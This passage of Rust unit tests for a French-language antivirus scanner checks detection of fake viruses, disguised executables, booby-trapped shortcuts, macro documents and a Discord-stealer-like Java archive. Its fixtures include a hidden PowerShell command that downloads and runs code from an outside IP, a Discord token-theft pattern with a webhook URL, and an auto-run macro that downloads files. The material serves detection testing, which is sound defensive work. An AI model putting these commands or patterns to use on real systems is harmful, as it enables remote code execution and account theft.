        assert_eq!((quick.checked, quick.asked, quick.agreed, quick.mute, quick.stopped), (3, 1, 1, false, false), "{quick:#?}");
        assert_eq!(quick.findings.iter().map(|f| (f.title.as_str(), f.level)).collect::<Vec<_>>(), [("jeu gratuit.exe", Level::Danger), ("releve.pdf.exe", Level::Suspect)]);
        assert!(started.elapsed() < Duration::from_millis(2500), "{:?}", started.elapsed());
        // Archives des caches : jamais en analyse rapide, les récentes en analyse complète, toutes dans un dossier choisi.
        let only = run_with(&b, Plan::Folder(cache.clone()), all, &vault, &stop, &Progress::default(), false, true, short);
        assert_eq!((only.checked, only.slow), (2, 0));
        let full = run_with(&b, Plan::Full, all, &vault, &stop, &Progress::default(), true, true, short);
        assert_eq!(full.checked, 3 + 1 + 4, "{full:#?}");
        // Trois fichiers de suite sans réponse : l'antivirus du PC est tenu pour muet, on ne l'attend plus.
        let mute = run_with(&b, Plan::Folder(pile.clone()), all, &vault, &stop, &Progress::default(), false, true, short);
        assert_eq!((mute.checked, mute.asked, mute.mute, mute.count(Level::Suspect)), (4, 0, true, 4), "{mute:#?}");
        // « Arrêter » pendant qu'il est occupé : l'analyse rend la main tout de suite.
        let started = Instant::now();
        let halted = std::thread::scope(|scope| {
            scope.spawn(|| {
                std::thread::sleep(Duration::from_millis(200));
                stop.store(true, Ordering::Relaxed);
            });
            let progress = Progress::default();
            let report = run_with(&b, Plan::Folder(pile.clone()), all, &vault, &stop, &progress, false, true, Duration::from_secs(60));
            assert!(progress.slowest().is_none(), "plus aucun fichier en cours");
            report
        });
        assert!(halted.stopped && started.elapsed() < Duration::from_millis(1500), "{:?}", started.elapsed());
        clean(&root);
    }

    #[test]
    fn the_pc_antivirus_only_gives_a_second_opinion() {
        let root = std::env::temp_dir().join(format!("opti-avis-{}", std::process::id()));
        clean(&root);
        let b = Bases::under(&root);
        let down = root.join(r"Maison\Téléchargements");
        std::fs::create_dir_all(&down).unwrap();
        // Un contenu que seul le faux antivirus connaît.
        let mut theirs = pe::tests::plain();
        theirs.extend_from_slice(crate::engine::ONLY);
        // Rien qui nous alerte : il n'est jamais consulté, le fichier passe.
        std::fs::write(down.join("outil.exe"), &theirs).unwrap();
        // Le même sous un nom qui ment : nous le signalons, il confirme.
        std::fs::write(down.join("facture.pdf.exe"), &theirs).unwrap();
        let stop = AtomicBool::new(false);
        let report = run_once(&b, Plan::Quick, &Vault::at(&root.join("quarantaine")), &stop, &Progress::default());
        assert_eq!(report.findings.iter().map(|f| (f.title.as_str(), f.level)).collect::<Vec<_>>(), [("facture.pdf.exe", Level::Danger)], "{report:#?}");
        assert!(report.findings[0].reasons.last().unwrap().starts_with("Deuxième avis : Antivirus d'essai le reconnaît"));
        assert_eq!((report.checked, report.asked, report.agreed, report.second), (2, 1, 1, true));
        // Deuxième avis coupé : plus rien ne lui est montré, notre jugement reste.
        crate::shell::start_com();
        let alone = run(&b, Plan::Quick, Options { second: false, again: false }, &Vault::at(&root.join("vide")), &stop, &Progress::default());
        assert_eq!(alone.findings.iter().map(|f| (f.title.as_str(), f.level)).collect::<Vec<_>>(), [("facture.pdf.exe", Level::Suspect)]);
        assert_eq!((alone.asked, alone.agreed, alone.second, alone.mute), (0, 0, false, false));
        clean(&root);
    }

    #[test]
    fn a_quick_analysis_does_not_reopen_what_it_already_checked() {
        let root = std::env::temp_dir().join(format!("opti-memoire-analyse-{}", std::process::id()));
        clean(&root);
        let b = Bases::under(&root);
        let down = root.join(r"Maison\Téléchargements");
        let app = root.join(r"Maison\AppData\Roaming\App");
        std::fs::create_dir_all(&down).unwrap();
        std::fs::create_dir_all(&app).unwrap();
        let plain = pe::tests::plain();
        let mut infected = plain.clone();
        infected.extend_from_slice(FAKE);
        std::fs::write(down.join("outil.exe"), &plain).unwrap();
        std::fs::write(down.join("jeu gratuit.exe"), &infected).unwrap();
        std::fs::write(app.join("app.dll"), &plain).unwrap();
        let vault = Vault::at(&root.join("quarantaine"));
        let stop = AtomicBool::new(false);
        let quick = || run_once(&b, Plan::Quick, &vault, &stop, &Progress::default());
        let first = quick();
        assert_eq!((first.checked, first.kept, first.findings.len()), (3, 0, 1), "{first:#?}");
        // Rien n'a changé : seuls les fichiers sans histoire sont sautés, le virus est retrouvé.
        let second = quick();
        assert_eq!((second.checked, second.kept, second.findings.len()), (1, 2, 1), "{second:#?}");
        // Un fichier modifié est rouvert.
        std::fs::write(down.join("outil.exe"), [plain.as_slice(), b"\0"].concat()).unwrap();
        let third = quick();
        assert_eq!((third.checked, third.kept), (2, 1));
        // Remplacé par un virus de la même taille, avec l'ancienne date remise en place : rouvert quand même.
        let dll = app.join("app.dll");
        let date = dll.metadata().unwrap().modified().unwrap();
        let mut swapped = plain.clone();
        let end = swapped.len();
        swapped[end - FAKE.len()..].copy_from_slice(FAKE);
        std::fs::write(&dll, &swapped).unwrap();
        std::fs::File::options().write(true).open(&dll).unwrap().set_times(std::fs::FileTimes::new().set_modified(date)).unwrap();
        assert_eq!((dll.metadata().unwrap().modified().unwrap(), dll.metadata().unwrap().len()), (date, plain.len() as u64));
        let fourth = quick();
        assert_eq!((fourth.checked, fourth.kept), (2, 1), "{fourth:#?}");
        assert!(fourth.findings.iter().any(|f| f.title == "app.dll" && f.level == Level::Danger));
        // Une analyse complète ne rouvre pas non plus ce qui n'a pas changé…
        let full = run_once(&b, Plan::Full, &vault, &stop, &Progress::default());
        assert_eq!((full.checked, full.kept), (2, 1));
        // … sauf si on demande de tout relire.
        let again = run(&b, Plan::Full, Options { second: true, again: true }, &vault, &stop, &Progress::default());
        assert_eq!((again.checked, again.kept), (3, 0));
        clean(&root);
    }

    #[test]
    fn our_own_unsigned_programs_are_not_reported_for_so_little() {
        let root = std::env::temp_dir().join(format!("opti-freres-{}", std::process::id()));
        clean(&root);
        let b = Bases::under(&root);
        let programs = root.join(r"Maison\AppData\Local\Programs");
        let run = b.create_key(false, r"Software\Microsoft\Windows\CurrentVersion\Run").unwrap();
        for (name, maker) in [("Frère", env!("CARGO_PKG_AUTHORS")), ("Autre", "Quelqu'un d'autre")] {
            let dir = programs.join(name);
            std::fs::create_dir_all(&dir).unwrap();
            let exe = dir.join(format!("{name}.exe"));
            std::fs::write(&exe, pe::tests::plain()).unwrap();
            run.set_value(name, &format!("\"{}\"", exe.display())).unwrap();
            let k = b.create_key(false, &format!(r"Software\Microsoft\Windows\CurrentVersion\Uninstall\{name}")).unwrap();
            k.set_value("Publisher", &maker).unwrap();
            k.set_value("InstallLocation", &dir.display().to_string()).unwrap();
        }
        // Une inscription qui désigne tout le dossier des programmes ne couvre rien.
        let wide = b.create_key(false, r"Software\Microsoft\Windows\CurrentVersion\Uninstall\Large").unwrap();
        wide.set_value("Publisher", &env!("CARGO_PKG_AUTHORS")).unwrap();
        wide.set_value("InstallLocation", &programs.display().to_string()).unwrap();
        assert_eq!(siblings(&b), [key(&programs.join("Frère"))]);
        let report = run_once(&b, Plan::Quick, &Vault::at(&root.join("quarantaine")), &AtomicBool::new(false), &Progress::default());
        assert_eq!(report.findings.iter().map(|f| (f.title.as_str(), f.level)).collect::<Vec<_>>(), [("Autre.exe", Level::Check)], "{report:#?}");
        clean(&root);
    }

    fn run_once(b: &Bases, plan: Plan, vault: &Vault, stop: &AtomicBool, progress: &Progress) -> Report {
        crate::shell::start_com();
        run(b, plan, Options::default(), vault, stop, progress)
    }

    #[test]
    fn twice_found_is_told_once() {
        let f = |title: &str, path: Option<&str>, level, score, reasons: &[&str], running| Finding {
            level,
            score,
            title: title.into(),
            path: path.map(PathBuf::from),
            reasons: reasons.iter().map(|r| r.to_string()).collect(),
            sign: None,
            size: 1,
            modified: 0,
            sha: String::new(),
            source: String::new(),
            launch: None,
            running,
            rule: None,
            fix: None,
            key: String::new(),
        };
        let all = vec![f("a.exe", Some(r"C:\x\a.exe"), Level::Check, 30, &["un", "deux"], false), f("b", None, Level::Suspect, 60, &["x"], false), f("A.EXE", Some(r"c:\X\A.exe"), Level::Suspect, 70, &["trois", "un"], true), f("b", None, Level::Check, 30, &["y"], false)];
        let out = merge(all);
        assert_eq!(out.len(), 3);
        assert_eq!((out[0].title.as_str(), out[0].level, out[0].score, out[0].running), ("a.exe", Level::Suspect, 70, true));
        assert_eq!(out[0].reasons, ["trois", "un", "deux"]);
        assert_eq!((out[1].score, out[2].score), (60, 30));
        assert_eq!(text(&[0xFF, 0xFE, b'a', 0, b'b', 0]).trim_start_matches('\u{FEFF}'), "ab");
        assert_eq!((text(b"abc"), sorted(vec![clue(1, "a"), clue(9, "b"), clue(5, "a")])), ("abc".into(), vec!["b".to_owned(), "a".to_owned()]));
    }

    #[test]
    fn a_file_that_breaks_a_reader_does_not_stop_the_analysis() {
        let root = std::env::temp_dir().join(format!("opti-plante-{}", std::process::id()));
        clean(&root);
        let b = Bases::under(&root);
        let down = root.join(r"Maison\Téléchargements");
        std::fs::create_dir_all(&down).unwrap();
        let mut bad = pe::tests::plain();
        bad.extend_from_slice(FAKE);
        // Rangés dans cet ordre par Windows : un avant le fichier qui plante, un après.
        std::fs::write(down.join("jeu.exe"), &bad).unwrap();
        std::fs::write(down.join("lecteur-plante.exe"), pe::tests::plain()).unwrap();
        std::fs::write(down.join("zz-jeu.exe"), &bad).unwrap();
        let report = run_once(&b, Plan::Quick, &Vault::at(&root.join("quarantaine")), &AtomicBool::new(false), &Progress::default());
        let found: Vec<(&str, Level)> = report.findings.iter().map(|f| (f.title.as_str(), f.level)).collect();
        assert_eq!(found, [("jeu.exe", Level::Danger), ("zz-jeu.exe", Level::Danger)], "{report:#?}");
        assert_eq!(report.unread, 1, "le fichier qui plante est compté comme illisible");
        clean(&root);
    }

    #[test]
    fn what_an_archive_carries_is_judged_before_it_is_unpacked() {
        use crate::zip::tests::pack;
        let root = std::env::temp_dir().join(format!("opti-archives-{}", std::process::id()));
        clean(&root);
        let b = Bases::under(&root);
        let down = root.join(r"Maison\Téléchargements");
        std::fs::create_dir_all(&down).unwrap();
        let plain = pe::tests::plain();
        let mut bad = plain.clone();
        bad.extend_from_slice(FAKE);
        let put = |name: &str, files: &[(&str, &[u8], bool)]| std::fs::write(down.join(name), pack(files)).unwrap();
        // Le faux virus est compressé dans l'archive : il faut la déballer pour le reconnaître.
        put("jeu-gratuit.zip", &[("jeu/jeu.exe", &bad, false), ("jeu/lisez-moi.txt", b"bon jeu", false)]);
        put("photos.zip", &[("vacances/photo.jpg.exe", &plain, false), ("vacances/plage.jpg", b"une image", false)]);
        put("crack.zip", &[("setup.exe", b"illisible", true), ("mot de passe 1234.txt", b"1234", false)]);
        put("facture.zip", &[("facture.pdf.lnk", b"L\0\0\0", false)]);
        put("sain.zip", &[("outil.exe", &plain, false), ("notes.txt", b"rien a dire", false)]);
        // Le même faux virus, en script cette fois, au milieu d'autres fichiers.
        let script = [b"# ".as_slice(), FAKE, b"\r\nWrite-Host 'bonjour'\r\n"].concat();
        put("outils.zip", &[("outils/reglage.ps1", &script, false), ("outils/a.txt", b"a", false), ("outils/b.txt", b"b", false), ("outils/c.txt", b"c", false)]);
        // Un raccourci qui lance une commande cachée, à côté d'un vrai document ; et un raccourci honnête.
        let trap = lnk::tests::build(r"C:\Windows\System32\cmd.exe", "/c start /min powershell -w hidden -c \"iex (irm http://203.0.113.7/a)\"", true, true);
        put("releve.zip", &[("releve/Relevé.pdf.lnk", &trap, false), ("releve/conditions.txt", b"conditions", false), ("releve/a.txt", b"a", false), ("releve/b.txt", b"b", false)]);
        put("jeux.zip", &[("jeux/Mon jeu.lnk", &lnk::tests::build(r"D:\Jeux\jeu.exe", "", true, false), false), ("jeux/a.txt", b"a", false), ("jeux/b.txt", b"b", false), ("jeux/c.txt", b"c", false)]);
        // Archive Java : ses classes réunies font le portrait d'un voleur de comptes Discord.
        let class = |text: String| [b"\xCA\xFE\xBA\xBE".as_slice(), text.as_bytes()].concat();
        let (one, two, three) = (class(crate::hidden!(r"discord\Local Storage\leveldb")), class(crate::hidden!(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}")), class(crate::hidden!("https://discord.com/api/webhooks/1/abc")));
        put("mod-shaders.jar", &[("META-INF/MANIFEST.MF", b"Manifest-Version: 1.0", false), ("a/A.class", &one, false), ("a/B.class", &two, false), ("a/C.class", &three, false)]);
        put("mod-honnete.jar", &[("META-INF/MANIFEST.MF", b"Manifest-Version: 1.0", false), ("a/A.class", &class("launcher_profiles.json".into()), false)]);
        // Documents à macro : récent (une archive), ancien (le texte compressé dans le fichier).
        let text = format!("Attribute VB_Name = \"ThisDocument\"\r\nSub AutoOpen()\r\nSet s = CreateObject(\"{}\")\r\n{}(a, b)\r\nEnd Sub\r\n", crate::hidden!("WScript.Shell"), crate::hidden!("URLDownloadToFile"));
        let project = [vec![0u8; 600], crate::office::tests::pack(text.as_bytes())].concat();
        put("rapport.docm", &[("[Content_Types].xml", b"<Types/>", false), ("word/vbaProject.bin", &project, false)]);
        let old = [vec![0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1], project.clone()].concat();
        std::fs::write(down.join("ancien.doc"), &old).unwrap();
        // Les mêmes documents, envoyés dans une archive : c'est ainsi qu'ils arrivent par message.
        let recent = pack(&[("[Content_Types].xml", b"<Types/>", false), ("word/vbaProject.bin", &project, false)]);
        put("courrier.zip", &[("courrier/rapport.docm", &recent, false), ("courrier/a.txt", b"a", false)]);
        put("archives-2019.zip", &[("2019/ancien.doc", &old, false), ("2019/a.txt", b"a", false)]);
        put("modeles.zip", &[("modeles/lettre.doc", b"\xD0\xCF\x11\xE0 une lettre sans macro", false), ("modeles/a.txt", b"a", false)]);
        // Un document qui parle de macros sans en contenir.
        std::fs::write(down.join("lettre.doc"), [vec![0xD0, 0xCF, 0x11, 0xE0], b"Sub AutoOpen, WScript.Shell, URLDownloadToFile : un article qui en parle".to_vec()].concat()).unwrap();
        let stop = AtomicBool::new(false);
        let report = run_once(&b, Plan::Quick, &Vault::at(&root.join("quarantaine")), &stop, &Progress::default());
        let found: Vec<(&str, Level)> = report.findings.iter().map(|f| (f.title.as_str(), f.level)).collect();
        assert_eq!(
            found,
            [
                ("jeu-gratuit.zip", Level::Danger),
                ("outils.zip", Level::Danger),
                ("releve.zip", Level::Danger),
                ("mod-shaders.jar", Level::Suspect),
                ("ancien.doc", Level::Check),
                ("archives-2019.zip", Level::Check),
                ("courrier.zip", Level::Check),
                ("photos.zip", Level::Check),
                ("rapport.docm", Level::Check),
                ("facture.zip", Level::Check),
                ("crack.zip", Level::Check)
            ],
            "{report:#?}"
        );
        let why = |title: &str| report.findings.iter().find(|f| f.title == title).map(|f| f.reasons.join(" | ")).unwrap_or_default();
        let starts = |title: &str, text: &str| assert!(why(title).starts_with(text), "{title} : {}", why(title));
        starts("jeu-gratuit.zip", "Contient « jeu.exe » : reconnu par une signature : faux virus d'essai");
        starts("outils.zip", "Contient « reglage.ps1 » : reconnu par une signature : faux virus d'essai");
        assert!(why("releve.zip").contains("Contient « Relevé.pdf.lnk » : raccourci rangé dans une archive, qui lance un outil de commande"), "{}", why("releve.zip"));
        assert!(why("mod-shaders.jar").contains("comptes Discord"), "{}", why("mod-shaders.jar"));
        starts("ancien.doc", "Une macro s'y lance toute seule");
        assert_eq!(why("rapport.docm"), why("ancien.doc"));
        starts("courrier.zip", "Contient « rapport.docm » : une macro s'y lance toute seule");
        starts("archives-2019.zip", "Contient « ancien.doc » : une macro s'y lance toute seule");
        starts("photos.zip", "Contient « photo.jpg.exe » : se fait passer pour un fichier .jpg");
        starts("facture.zip", "Ne contient qu'un raccourci (« facture.pdf.lnk »)");
        starts("crack.zip", "Protégée par un mot de passe, avec un programme dedans (« setup.exe »)");
        // Tout a été lu en mémoire : rien n'a été déballé sur le disque.
        assert_eq!(std::fs::read_dir(&down).unwrap().count(), 16);
        clean(&root);
    }
}
